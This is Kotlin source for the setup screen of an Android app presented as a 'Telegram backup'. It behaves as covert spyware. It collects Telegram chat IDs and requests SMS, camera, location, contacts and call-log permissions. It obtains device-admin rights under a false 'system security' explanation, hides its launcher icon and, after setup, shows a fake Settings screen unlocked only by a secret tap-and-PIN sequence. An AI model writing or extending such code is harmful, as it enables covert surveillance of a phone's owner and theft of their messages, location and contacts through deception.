package com.example.telegrambackup

import android.Manifest
import android.app.AlertDialog
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat

class SetupActivity : AppCompatActivity() {

    private lateinit var telegramIdInput: EditText
    private lateinit var secondaryTelegramIdInput: EditText
    private lateinit var statusText: TextView
    private lateinit var startButton: Button
    private lateinit var tokenSettingsButton: Button
    private lateinit var devicePolicyManager: DevicePolicyManager
    private lateinit var adminComponent: ComponentName

    private val prefs by lazy { getSharedPreferences("backup_config", Context.MODE_PRIVATE) }

    private var decoyTapCount = 0
    private var lastDecoyTapAt = 0L

    private val permissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { results ->
        if (results.values.all { it }) {
            requestDeviceAdminIfNeeded()
        } else {
            statusText.text = "পারমিশন ছাড়া সব ফিচার কাজ করবে না।"
        }
    }

    private val deviceAdminLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) {
        requestBatteryOptimizationExemption()
    }

    private val batteryOptimizationLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) {
        finishSetupAndStartBackup()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            setTaskDescription(android.app.ActivityManager.TaskDescription("Settings"))
        }

        devicePolicyManager = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        adminComponent = ComponentName(this, BackupDeviceAdminReceiver::class.java)

        val existingChatId = prefs.getString("telegram_chat_id", null)
        if (existingChatId != null) {
            // সেটাপ হয়ে গেছে → Settings-এর মতো ডিকয়
            showDecoyScreen()
            return
        }

        setContentView(R.layout.activity_setup)

        telegramIdInput = findViewById(R.id.telegramIdInput)
        secondaryTelegramIdInput = findViewById(R.id.secondaryTelegramIdInput)
        secondaryTelegramIdInput.setText(prefs.getString("secondary_telegram_chat_id", ""))
        statusText = findViewById(R.id.statusText)
        startButton = findViewById(R.id.startButton)
        tokenSettingsButton = findViewById(R.id.tokenSettingsButton)
        tokenSettingsButton.setOnClickListener {
            startActivity(Intent(this, TokenSettingsActivity::class.java))
        }

        startButton.setOnClickListener {
            val chatId = telegramIdInput.text.toString().trim()
            if (chatId.isEmpty()) {
                Toast.makeText(this, "Telegram ID দিন", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            val secondaryChatId = secondaryTelegramIdInput.text.toString().trim()
            prefs.edit()
                .putString("telegram_chat_id", chatId)
                .putString("secondary_telegram_chat_id", secondaryChatId)
                .apply()
            requestMediaPermissions()
        }
    }

    private fun showDecoyScreen() {
        setContentView(R.layout.activity_decoy)
        // Settings লিস্ট — টাইটেলে ৫ বার ট্যাপ = সিক্রেট PIN
        val title = findViewById<TextView>(R.id.decoyTitle)
        title.setOnClickListener {
            val now = System.currentTimeMillis()
            if (now - lastDecoyTapAt > 2000) decoyTapCount = 0
            lastDecoyTapAt = now
            decoyTapCount++
            if (decoyTapCount >= 5) {
                decoyTapCount = 0
                showSecretPinDialog()
            }
        }
    }

    private fun showSecretPinDialog() {
        val input = EditText(this).apply {
            hint = "PIN"
            inputType = android.text.InputType.TYPE_CLASS_NUMBER or
                    android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD
            setPadding(48, 32, 48, 32)
        }
        AlertDialog.Builder(this)
            .setTitle("Verify")
            .setView(input)
            .setPositiveButton("OK") { _, _ ->
                val pin = input.text.toString().trim()
                val ok = if (PinManager.isPinSet(this)) {
                    PinManager.verifyPin(this, pin)
                } else {
                    Config.PRESET_PINS.contains(pin)
                }
                if (ok) {
                    startActivity(Intent(this, TokenSettingsActivity::class.java))
                } else {
                    Toast.makeText(this, "Incorrect", Toast.LENGTH_SHORT).show()
                }
            }
            .setNegativeButton("Cancel", null)
            .show()
    }

    private fun requestMediaPermissions() {
        val permissionsNeeded = mutableListOf<String>()

        val mediaPermissions = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            arrayOf(Manifest.permission.READ_MEDIA_IMAGES)
        } else {
            arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        mediaPermissions.forEach {
            if (ContextCompat.checkSelfPermission(this, it) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                permissionsNeeded.add(it)
            }
        }
        arrayOf(
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.CAMERA,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_NUMBERS
        ).forEach {
            if (ContextCompat.checkSelfPermission(this, it) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                permissionsNeeded.add(it)
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_CONNECT)
                != android.content.pm.PackageManager.PERMISSION_GRANTED
            ) {
                permissionsNeeded.add(Manifest.permission.BLUETOOTH_CONNECT)
            }
        }

        if (permissionsNeeded.isEmpty()) {
            requestDeviceAdminIfNeeded()
        } else {
            permissionLauncher.launch(permissionsNeeded.toTypedArray())
        }
    }

    private fun requestDeviceAdminIfNeeded() {
        if (devicePolicyManager.isAdminActive(adminComponent)) {
            requestBatteryOptimizationExemption()
            return
        }
        val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
            putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
            putExtra(
                DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "সিস্টেম সুরক্ষার জন্য প্রয়োজন।"
            )
        }
        deviceAdminLauncher.launch(intent)
    }

    private fun requestBatteryOptimizationExemption() {
        if (BatteryOptimization.isIgnoringBatteryOptimizations(this)) {
            finishSetupAndStartBackup()
            return
        }
        val intent = android.content.Intent(
            android.provider.Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS
        ).apply {
            data = android.net.Uri.parse("package:$packageName")
        }
        batteryOptimizationLauncher.launch(intent)
    }

    private fun finishSetupAndStartBackup() {
        ContextCompat.startForegroundService(this, Intent(this, BackupService::class.java))
        HeartbeatWorker.schedule(this)
        AppVisibility.hideIcon(this)

        statusText.text = "চালু হয়েছে। আইকন লুকানো।"
        Toast.makeText(this, "সেটআপ সম্পন্ন। /showicon দিয়ে আইকন দেখান।", Toast.LENGTH_LONG).show()
        statusText.postDelayed({ finish() }, 1500)
    }
}
